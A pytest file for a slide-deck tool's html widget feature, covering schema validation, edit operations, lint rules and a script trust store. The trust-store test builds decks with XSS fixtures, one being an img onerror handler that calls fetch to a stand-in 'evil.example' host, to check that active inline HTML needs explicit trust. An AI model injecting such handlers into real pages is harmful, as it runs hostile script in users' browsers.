"""Tests for M3-A: ``type: html`` widget schema, ops, lint rules, trust store, and cache helpers."""
from __future__ import annotations

import copy
import hashlib
import io
import json
from pathlib import Path

import pytest
from PIL import Image

from livedeck import cache, lint, ops, trust
from livedeck.model import EXTRA_TYPES, Deck


def _png_bytes(size=(160, 120), color="teal") -> bytes:
    buf = io.BytesIO()
    Image.new("RGB", size, color).save(buf, format="PNG")
    return buf.getvalue()


def _make_yaml_deck(tmp_path: Path, body: str) -> Deck:
    (tmp_path / "figures").mkdir(parents=True, exist_ok=True)
    (tmp_path / "figures" / "poster.png").write_bytes(_png_bytes())
    (tmp_path / "deck.yaml").write_text(body, encoding="utf-8")
    return Deck.load(tmp_path)


def _make_html_deck(tmp_path: Path, doc: dict, name: str = "talk.html") -> Path:
    doc_json = json.dumps(doc, ensure_ascii=False).replace("</", "<\\/")
    html_path = tmp_path / name
    html_path.write_text(
        '<!doctype html>\n<html lang="en" data-livedeck="2"><head><meta charset="utf-8"></head><body>\n'
        f'<script id="livedeck-doc" type="application/json">{doc_json}</script>\n'
        '<script id="livedeck-assets" type="application/json">{}</script>\n'
        '</body></html>\n',
        encoding="utf-8",
    )
    return html_path


# ====================================================================================================== model.py ===
def test_model_check_and_resolved_for_html_widgets(tmp_path: Path):
    assert "html" in EXTRA_TYPES

    bad = _make_yaml_deck(tmp_path / "bad", """\
livedeck: 1
slides:
  - id: s1
    template: free
    extras:
      - {id: no_box, type: html, html: "<p>hi</p>"}
      - {id: bad_html, type: html, box: [0, 0, 100, 100], html: 123}
      - {id: bad_js, type: html, box: [0, 0, 100, 100], js: 42}
      - {id: bad_ctrl, type: html, box: [0, 0, 100, 100], controls: [1, 2]}
      - {id: missing_poster, type: html, box: [0, 0, 100, 100], poster: figures/missing.png}
""")
    msgs = [f.message for f in bad.findings]
    assert any("no_box: needs `box" in m for m in msgs)
    assert any("bad_html: `html` must be a string" in m for m in msgs)
    assert any("bad_js: `js` must be a string" in m for m in msgs)
    assert any("bad_ctrl: `controls` must be a mapping" in m for m in msgs)
    assert any("missing_poster: missing poster figures/missing.png" in m for m in msgs)

    good = _make_yaml_deck(tmp_path / "good", """\
livedeck: 1
slides:
  - id: s1
    template: free
    extras:
      - id: boxed
        type: html
        box: [48, 110, 400, 300]
        html: "<div class='w'>Hello</div>"
        css: ".w { color: red; }"
        js: "export function mount(root, ctx) { return { destroy() {} }; }"
        poster: figures/poster.png
        controls: {title: "Demo", items: [{type: "slider", id: "k", min: 0, max: 10, value: 5}]}
        step: 2
        until: 4
        z: 3
        locked: true
        group: g1
        fill: "#ffffff"
        stroke: accent
        width: 2
        dash: dashed
        radius: 8
        rotate: 5
        opacity: 0.9
        shadow: [0, 2, 6, "rgba(0,0,0,0.2)"]
      - id: full
        type: html
        box: [0, 0, 960, 540]
        html: "<canvas></canvas>"
""")
    assert good.findings == []
    res = good.resolved()
    s1 = res["slides"][0]
    assert s1["steps"] == 3  # until=4 -> steps_seen includes 4-1=3
    els = {e["id"]: e for e in s1["elements"]}

    w = els["boxed"]
    assert w["kind"] == "html"
    assert w["role"] == "widget"
    assert w["box"] == [48.0, 110.0, 400.0, 300.0]
    assert w["pinned"] is False
    assert w["step"] == 2
    assert w["until"] == 4
    assert w["parent"] is None
    assert w["html"] == "<div class='w'>Hello</div>"
    assert w["css"] == ".w { color: red; }"
    assert w["js"] == "export function mount(root, ctx) { return { destroy() {} }; }"
    assert w["poster"] == "figures/poster.png"
    assert w["controls"] == {"title": "Demo", "items": [{"type": "slider", "id": "k", "min": 0, "max": 10, "value": 5}]}
    assert w["path"] == ["extras", 0]
    assert w["extra"] is True
    assert w["original"]["id"] == "boxed"
    assert w["z"] == 3 and w["locked"] is True and w["group"] == "g1"
    assert w["fill"] == "#ffffff"
    assert w["stroke"] == "#b42318"
    assert w["width"] == 2
    assert w["dash"] == "dashed"
    assert w["radius"] == 8
    assert w["rotate"] == 5
    assert w["opacity"] == 0.9
    assert w["shadow"] == [0, 2, 6, "rgba(0,0,0,0.2)"]

    full = els["full"]
    assert full["kind"] == "html" and full["box"] == [0.0, 0.0, 960.0, 540.0]
    assert full["width"] == 0


def test_model_resolved_poster_asset_id_in_html_deck(tmp_path: Path):
    png = _png_bytes()
    html_path = _make_html_deck(tmp_path, {
        "livedeck": 2,
        "slides": [
            {
                "id": "s1",
                "template": "free",
                "extras": [
                    {"id": "w", "type": "html", "box": [48, 110, 864, 370], "poster": "figures/poster.png"},
                    {"id": "w_sha", "type": "html", "box": [48, 110, 200, 100], "poster": "sha256:" + "0" * 64},
                ],
            }
        ],
    })
    deck = Deck.load(html_path)
    # Missing poster triggers check error initially
    assert any("missing poster figures/poster.png" in f.message for f in deck.findings)

    aid = deck.add_asset_bytes(png, "image/png", name="figures/poster.png")
    assert deck.check() == []
    els = {e["id"]: e for e in deck.resolved()["slides"][0]["elements"]}
    assert els["w"]["poster_asset_id"] == aid
    assert "poster_asset_id" not in els["w_sha"]


# ======================================================================================================== ops.py ===
def test_ops_add_set_html_deco_and_undo_on_yaml_and_html(monkeypatch, tmp_path: Path):
    monkeypatch.setenv("LIVEDECK_CACHE_DIR", str(tmp_path / "cache"))

    yaml_deck = _make_yaml_deck(tmp_path / "yaml_deck", """\
livedeck: 1
slides:
  - id: s1
    template: free
    title: Slide title
    extras:
      - {id: note, type: text, text: Plain text, box: [50, 50, 200, 40]}
""")
    html_path = _make_html_deck(tmp_path, {
        "livedeck": 2,
        "slides": [
            {
                "id": "s1",
                "template": "free",
                "title": "Slide title",
                "extras": [{"id": "note", "type": "text", "text": "Plain text", "box": [50, 50, 200, 40]}],
            }
        ],
    })
    html_deck = Deck.load(html_path)

    for label, deck in (("yaml", yaml_deck), ("html", html_deck)):
        summary = ops.apply(deck, {
            "op": "add_element",
            "slide": "s1",
            "element": {
                "id": "sim",
                "type": "html",
                "css": ".box { padding: 4px; }",
                "js": "export function mount(root) { return {}; }",
                "controls": {"title": "Sim", "items": [{"type": "button", "id": "go", "label": "Go"}]},
            },
        })
        assert summary == "p1 s1: html sim added"
        el = {e["id"]: e for e in deck.resolved()["slides"][0]["elements"]}["sim"]
        assert el["box"] == [48.0, 110.0, 864.0, 370.0]
        assert el["html"] == ""
        assert el["css"] == ".box { padding: 4px; }"

        # Expect mismatch on add_element refuses cleanly
        with pytest.raises(ops.OpError):
            ops.apply(deck, {"op": "add_element", "slide": "s1", "element": {"type": "html"}, "expect": ["wrong"]})

        # set_html refuses non-html targets
        with pytest.raises(ops.OpError, match="not an html widget"):
            ops.apply(deck, {"op": "set_html", "at": "s1/note", "html": "<p>no</p>"})

        # set_html refuses stale expect (str and dict)
        with pytest.raises(ops.OpError, match="changed since you saw it"):
            ops.apply(deck, {"op": "set_html", "at": "s1/sim", "html": "<p>new</p>", "expect": "stale"})
        with pytest.raises(ops.OpError, match="js changed"):
            ops.apply(deck, {"op": "set_html", "at": "s1/sim", "html": "<p>new</p>", "expect": {"js": "other"}})

        # Snapshot before set_html to test undo/rollback
        before = copy.deepcopy(deck.doc)
        res = ops.apply(deck, {
            "op": "set_html",
            "at": "s1/sim",
            "html": "<div>Updated</script></div>",
            "css": ".box { color: blue; }</style>",
            "js": "export function mount() { return { onStep() {} }; }",
            "controls": None,
            "expect": {"html": "", "css": ".box { padding: 4px; }"},
        })
        assert res == "p1 s1: sim html updated"
        updated = {e["id"]: e for e in deck.resolved()["slides"][0]["elements"]}["sim"]
        assert updated["html"] == "<div>Updated</script></div>"
        assert updated["controls"] is None

        # set_deco on type: html
        ops.apply(deck, {
            "op": "set_deco",
            "at": "s1/sim",
            "deco": {"fill": "#f8fafc", "stroke": "#334155", "width": 2, "radius": 10, "opacity": 0.85, "z": 5, "locked": True},
        })

        # Atomic apply_all rollback on failure preserves state
        snap_before_fail = deck.dumps()
        with pytest.raises(ops.OpError):
            ops.apply_all(deck, [
                {"op": "set_html", "at": "s1/sim", "html": "<p>temp</p>"},
                {"op": "set_html", "at": "s1/missing", "html": "<p>fail</p>"},
            ])
        assert deck.dumps() == snap_before_fail

        # Clearing html -> "" and css -> absent
        ops.apply(deck, {"op": "set_html", "at": "s1/sim", "html": None, "css": None})
        cleared = {e["id"]: e for e in deck.resolved()["slides"][0]["elements"]}["sim"]
        assert cleared["html"] == "" and cleared["css"] == ""

        # Restore earlier html via snapshot/ops.commit round-trip
        deck.doc = before
        ops.commit(deck, [
            {"op": "set_html", "at": "s1/sim", "html": "<p>Committed</script></p>", "expect": ""},
            {"op": "set_deco", "at": "s1/sim", "deco": {"radius": 12, "locked": False}},
        ])
        reloaded = Deck.load(deck.dir if label == "yaml" else deck.path)
        el_reloaded = {e["id"]: e for e in reloaded.resolved()["slides"][0]["elements"]}["sim"]
        assert el_reloaded["html"] == "<p>Committed</script></p>"
        assert el_reloaded["radius"] == 12
        assert el_reloaded["locked"] is False


# ======================================================================================================= lint.py ===
def test_lint_widget_rules_and_words_exclusion(tmp_path: Path):
    (tmp_path / "figures").mkdir()
    (tmp_path / "figures" / "p.png").write_bytes(_png_bytes())
    (tmp_path / "deck.yaml").write_text(r"""livedeck: 1
slides:
  - id: w_bounds
    template: free
    title: Widget bounds check on this slide
    extras:
      - {id: out_right, type: html, box: [900, 100, 100, 100], html: "<p>x</p>"}
      - {id: out_left, type: html, box: [-5, 10, 100, 100], html: "<p>x</p>"}
      - {id: ok_full, type: html, box: [0, 0, 960, 540], html: "<p>ok</p>"}
  - id: w_empty
    template: free
    title: Widget empty check on this slide
    extras:
      - {id: empty_w, type: html, box: [48, 110, 200, 200], css: ".a{}"}
      - {id: poster_only, type: html, box: [300, 110, 200, 200], poster: figures/p.png}
  - id: w_syntax
    template: free
    title: Widget syntax and word exclusion check
    extras:
      - id: bad_brace
        type: html
        box: [48, 110, 300, 200]
        js: "export function mount(root, ctx) { const x = 1;"
      - id: bad_str
        type: html
        box: [360, 110, 300, 200]
        js: "const msg = 'unterminated;"
      - id: valid_modern
        type: html
        box: [48, 320, 400, 180]
        html: "<p>one two three four five six seven eight nine ten eleven twelve thirteen fourteen fifteen sixteen seventeen eighteen nineteen twenty twentyone twentytwo twentythree twentyfour twentyfive twentysix twentyseven twentyeight twentynine thirty thirtyone thirtytwo</p>"
        js: |
          // valid modern ES module with regex, division, and template string
          export function mount(root, ctx) {
            const half = ctx.step / 2;
            const re = /foo\/bar[a/b]+/gi;
            const label = `step ${half} ${re.test("foo/bar")}`;
            return { onStep(s) { root.textContent = label + s; } };
          }
""", encoding="utf-8")
    resolved = Deck.load(tmp_path).resolved()
    measured = {
        "slides": {
            "w_syntax": {
                "elements": {
                    "valid_modern": {"widget_error": "TypeError: boom in mount"},
                }
            }
        }
    }
    findings = lint.lint(resolved, measured=measured)

    bounds = [f for f in findings if f["rule"] == "widget_bounds"]
    assert {f["el"] for f in bounds} == {"out_right", "out_left"}
    assert all(f["level"] == "warning" for f in bounds)

    empties = [f for f in findings if f["rule"] == "widget_empty"]
    assert [f["el"] for f in empties] == ["empty_w"]
    assert empties[0]["level"] == "warning"

    syntaxes = [f for f in findings if f["rule"] == "widget_syntax"]
    assert {f["el"] for f in syntaxes} == {"bad_brace", "bad_str", "valid_modern"}
    assert all(f["level"] == "error" for f in syntaxes)
    assert any("boom in mount" in f["message"] for f in syntaxes if f["el"] == "valid_modern")

    # Without measured widget_error, valid_modern produces zero widget_syntax errors
    unmeasured = lint.lint(resolved)
    assert {f["el"] for f in unmeasured if f["rule"] == "widget_syntax"} == {"bad_brace", "bad_str"}

    # words rule skips kind == "html" markup completely
    assert [f for f in unmeasured if f["rule"] == "words" and f["slide"] == "w_syntax"] == []


# ====================================================================================================== trust.py ===
def test_trust_store_xss_html_and_path_invalidation(monkeypatch, tmp_path: Path):
    trust_path = tmp_path / "cfg" / "trusted.json"
    monkeypatch.setenv("LIVEDECK_TRUST_FILE", str(trust_path))
    assert trust.trust_file() == trust_path

    # 1. Deck with no active html/js (css/poster only) is implicitly trusted
    no_active = _make_html_deck(tmp_path, {
        "livedeck": 2,
        "slides": [{"id": "s1", "template": "free", "extras": [
            {"id": "w", "type": "html", "box": [0, 0, 200, 100], "css": ".x{}", "poster": "data:image/png;base64,AA=="}
        ]}],
    }, name="passive.html")
    d_passive = Deck.load(no_active)
    assert trust.scripts_digest(d_passive) is None
    assert trust.has_active_widget_content(d_passive) is False
    assert trust.is_trusted(no_active, d_passive) is True
    assert trust.allow_file(no_active, d_passive) is None

    # 2. Deck with inline HTML5 event-handler XSS (empty js, non-empty html) MUST require trust!
    xss_path = _make_html_deck(tmp_path, {
        "livedeck": 2,
        "slides": [{"id": "s1", "template": "free", "extras": [
            {"id": "w", "type": "html", "box": [0, 0, 200, 100], "html": '<img src="x" onerror="fetch(\'https://evil.example\')">'}
        ]}],
    }, name="xss.html")
    d_xss = Deck.load(xss_path)
    digest = trust.scripts_digest(d_xss)
    assert digest is not None and len(digest) == 64
    assert trust.has_active_widget_content(d_xss) is True
    assert trust.is_trusted(xss_path, d_xss) is False

    # Allow for xss_path
    assert trust.allow_file(xss_path, d_xss, by="tester") == digest
    assert trust.is_trusted(xss_path, d_xss) is True
    assert digest in trust.list_trusted()

    # Path-change invalidation: identical content at a different path is NOT trusted
    moved_path = tmp_path / "moved.html"
    moved_path.write_text(xss_path.read_text(encoding="utf-8"), encoding="utf-8")
    assert trust.is_trusted(moved_path, Deck.load(moved_path)) is False

    # Digest-change invalidation: modifying html, css, or js invalidates trust
    ops.apply(d_xss, {"op": "set_html", "at": "s1/w", "html": "<img src=x onerror=alert(2)>"})
    assert trust.is_trusted(xss_path, d_xss) is False

    # Re-allow under XDG_CONFIG_HOME fallback when LIVEDECK_TRUST_FILE is unset
    monkeypatch.delenv("LIVEDECK_TRUST_FILE")
    xdg_cfg = tmp_path / "xdg"
    monkeypatch.setenv("XDG_CONFIG_HOME", str(xdg_cfg))
    assert trust.trust_file() == xdg_cfg / "livedeck" / "trusted.json"
    d_js = Deck.load(_make_html_deck(tmp_path, {
        "livedeck": 2,
        "slides": [{"id": "s1", "template": "free", "extras": [
            {"id": "w", "type": "html", "box": [0, 0, 200, 100], "js": "export function mount(){}"}
        ]}],
    }, name="scripted.html"))
    d2 = trust.allow_file(d_js.path, d_js)
    assert d2 is not None and trust.is_trusted(d_js.path, d_js) is True
    assert trust.revoke_file(d_js.path) is True
    assert trust.is_trusted(d_js.path, d_js) is False
    assert trust.revoke_file(d_js.path) is False


def test_cache_allow_figure_helper_exposed():
    assert callable(cache.allow_figure)
    assert callable(cache.waiting_folders)
    assert cache.allow is cache.allow_figure
